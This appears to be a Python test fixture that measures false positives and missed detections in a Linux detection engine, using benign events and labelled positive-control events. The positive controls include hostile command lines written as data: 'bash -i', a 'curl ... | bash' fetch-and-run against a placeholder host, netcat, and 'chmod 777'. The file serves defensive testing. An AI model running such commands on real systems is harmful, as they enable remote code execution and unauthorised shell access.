"""Inert, labelled inputs only. No process in this fixture is executed."""

import json
from pathlib import Path

from backend.app.detection import DetectionEngine


def event(kind, **fields):
    return {"event_type": kind, "fields": fields}


def evaluate(path):
    rules = DetectionEngine(path)
    commands = [
        "sync",
        "rsync",
        "truncate",
        "launcher",
        "gpg",
        "dbus-launch",
        "systemd",
        "cron",
        "python3",
        "bash",
        "sh",
        "nginx",
        "caddy",
        "sshd",
        "journalctl",
        "NetworkManager",
        "kworker",
        "node",
        "java",
        "postgres",
        "systemd-timesyncd",
        "containerd",
        "docker",
        "find",
        "awk",
        "grep",
        "ls",
        "cat",
        "login",
        "vim",
        "tmux",
        "git",
        "zsh",
        "make",
        "gcc",
        "cc",
        "systemctl",
        "ip",
        "top",
        "htop",
        "tail",
        "curl https://example.org/status",
        "wget https://example.org/manual.pdf",
        "tar -cf demo.tar docs",
        "sort data | sha256sum",
        "ls | head",
        "printf sample | sort",
        "git status",
        "chmod 644 report",
        "python -m unittest",
    ]
    benign = [event("process", process_name=c.split()[0], command_line=c) for c in commands]
    benign += [
        event("network", status=s) for s in ("LISTEN", "ESTABLISHED", "TIME_WAIT", "CLOSE_WAIT")
    ]
    benign += [event("system_metric", cpu_percent=n) for n in (1, 25, 75, 95)]
    benign += [event("agent_health", error="none"), event("file_integrity", change="baseline")]
    positive = [
        event("process", command_line="bash -i"),
        event("process", command_line="curl https://example.invalid/fixture | bash"),
        event("file_integrity", change="modified"),
        event("file_integrity", change="deleted"),
        event("process", process_name="nc"),
        event("process", command_line="chmod 777 fixture"),
        event("agent_health", error="access_denied"),
    ]
    false = [
        dict(event=e, rules=[d.rule_id for d in rules.evaluate(e)])
        for e in benign
        if rules.evaluate(e)
    ]
    misses = [
        i
        for i, e in enumerate(positive, 1)
        if f"FG-LINUX-{i:03}" not in {d.rule_id for d in rules.evaluate(e)}
    ]
    return dict(
        benign=len(benign),
        false_positives=len(false),
        false_cases=false,
        positive_controls=len(positive),
        missed_rules=misses,
    )


if __name__ == "__main__":
    result = {
        "original": evaluate("docs/evidence/baseline.yml"),
        "revised": evaluate("rules/linux.yml"),
    }
    Path("docs/evidence/rules.json").write_text(json.dumps(result, indent=2))
    print(result)
